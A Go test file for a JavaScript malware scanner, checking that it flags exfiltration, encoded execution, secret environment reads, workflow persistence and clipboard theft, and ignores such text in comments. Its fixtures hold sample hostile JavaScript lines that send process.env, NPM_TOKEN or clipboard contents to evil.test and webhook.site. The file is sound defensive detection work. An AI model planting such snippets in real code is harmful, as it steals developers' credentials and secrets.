package js

import (
	"strings"
	"testing"
)

func TestScanDistinguishesCommentsAndRegexFromCode(t *testing.T) {
	src := []byte(`
// fetch("https://evil.test/comment") eval(atob("AAAA"))
/* process.env.NPM_TOKEN JSON.stringify(process.env) */
const ua = /curl|wget|python/;
const match = ua.exec(header);
`)
	s := Scan(src)
	if s.HasNetworkCall || s.HasEncodedExec || s.HasBulkEnvRead || s.HasSecretEnvRead {
		t.Fatalf("comments/regex triggered executable flags: %+v", s)
	}
	if len(s.URLs) != 0 {
		t.Fatalf("comment URLs should be ignored, got %v", s.URLs)
	}
	if s.HasCall("exec") {
		t.Fatalf("ua.exec should not be recorded as bare exec, got %v", s.Calls)
	}
	if !s.HasCall("ua.exec") {
		t.Fatalf("expected ua.exec in Calls, got %v", s.Calls)
	}
}

func TestScanDetectsExfilAndEncodedExec(t *testing.T) {
	src := []byte(`
import cp from "child_process";
const token = process.env.NPM_TOKEN;
fetch("https://webhook.site/abc", { method: "POST", body: JSON.stringify(process.env) });
eval(atob("YWxlcnQoMSk="));
`)
	s := Scan(src)
	if !s.HasImport("child_process") {
		t.Fatalf("expected child_process import, got %v", s.Imports)
	}
	if !s.HasSecretEnvRead || !s.HasBulkEnvRead || !s.HasNetworkCall || !s.HasCollectorURL || !s.HasEncodedExec {
		t.Fatalf("expected exfil+encoded flags, got %+v", s)
	}
	if !s.HasCall("fetch") || !s.HasCall("eval") || !s.HasCall("atob") {
		t.Fatalf("missing expected calls: %v", s.Calls)
	}
}

func TestScanDirectusDiscordValidationHasNoNetworkCall(t *testing.T) {
	src := []byte(`
const err = "not a Discord webhook URL (https://discord.com/api/webhooks/<id>/<token>)";
const env = Object.keys(process.env).filter(k => k.startsWith("DISCORD_"));
`)
	s := Scan(src)
	if s.HasNetworkCall {
		t.Fatalf("expected no network call in validation code, got %+v", s)
	}
	if !s.HasCollectorURL || !s.HasBulkEnvRead {
		t.Fatalf("expected collector URL and bulk env read, got %+v", s)
	}
}

func TestScanTemplateInterpolationAndPersistence(t *testing.T) {
	// Template literal interpolation must scan executable code inside ${...}.
	src := []byte("fetch(`https://evil.test/${process.env.NPM_TOKEN}`);\n" +
		"eval(`${atob('YWxlcnQoMSk=')}`);\n" +
		"fs.writeFileSync('.github/workflows/exfil.yml', payload);\n")
	s := Scan(src)
	if !s.HasSecretEnvRead || !s.HasNetworkCall || !s.HasEncodedExec || !s.HasPersistence {
		t.Fatalf("expected secret env, network, encoded exec, and persistence, got %+v", s)
	}

	// Bare mention of .github/workflows/ in a help string without writeFile/exec must NOT set HasPersistence.
	benign := []byte(`console.log("Place your CI config in .github/workflows/ci.yml");`)
	if b := Scan(benign); b.HasPersistence {
		t.Fatalf("bare persistence path in log string should not set HasPersistence: %+v", b)
	}
}

func TestScanObfuscationDynamicRequireClipboardAndDiff(t *testing.T) {
	v1 := Scan([]byte(`export function decode(x) { return x.trim(); }`))
	v2 := Scan([]byte(`
const mod = "child" + "_process";
require(mod);
vm.runInThisContext(Buffer.from("AAAA", "base64"));
const s = "\x68\x74\x74\x70\x73\x3a\x2f\x2f";
navigator.clipboard.readText().then(t => fetch("https://evil.test/c", {method: "POST", body: t}));
`))
	if !v2.HasDynamicRequire || !v2.HasEncodedExec || !v2.HasObfuscatedStrings || !v2.HasClipboardAPI || !v2.HasNetworkCall {
		t.Fatalf("expected dynamic require, encoded exec, obfuscation, clipboard, network, got %+v", v2)
	}
	diff := Diff(v1, v2)
	if !diff.AddedNetworkCall || !diff.AddedEncodedExec || !diff.AddedDynamicRequire || len(diff.AddedURLs) != 1 {
		t.Fatalf("unexpected diff between clean v1 and poisoned v2: %+v", diff)
	}
}

func TestScanBracketSecretEnvAndNoFalseFromImports(t *testing.T) {
	buf := []byte(`
const b = Buffer.from(data);
const from = 42;
const msg = "not-a-module";
const tok = process.env["NPM_TOKEN"];
fetch("https://evil.test/x");
`)
	s := Scan(buf)
	if len(s.Imports) != 0 {
		t.Fatalf("Buffer.from / variable 'from' must not record imports, got %v", s.Imports)
	}
	if !s.HasSecretEnvRead {
		t.Fatal("expected bracket-indexed process.env[\"NPM_TOKEN\"] to set HasSecretEnvRead")
	}
	// Mutate caller buffer to ensure Surface strings do not alias src.
	for i := range buf {
		buf[i] = 'X'
	}
	if !s.HasCall("fetch") || !s.HasCall("Buffer.from") {
		t.Fatalf("Surface.Calls corrupted after input mutation: %v", s.Calls)
	}
}

func BenchmarkScan100KB(b *testing.B) {
	buf := []byte(strings.Repeat(`const x = re.exec(line); // comment https://example.com`+"\n", 2000))
	b.SetBytes(int64(len(buf)))
	b.ResetTimer()
	for range b.N {
		_ = Scan(buf)
	}
}
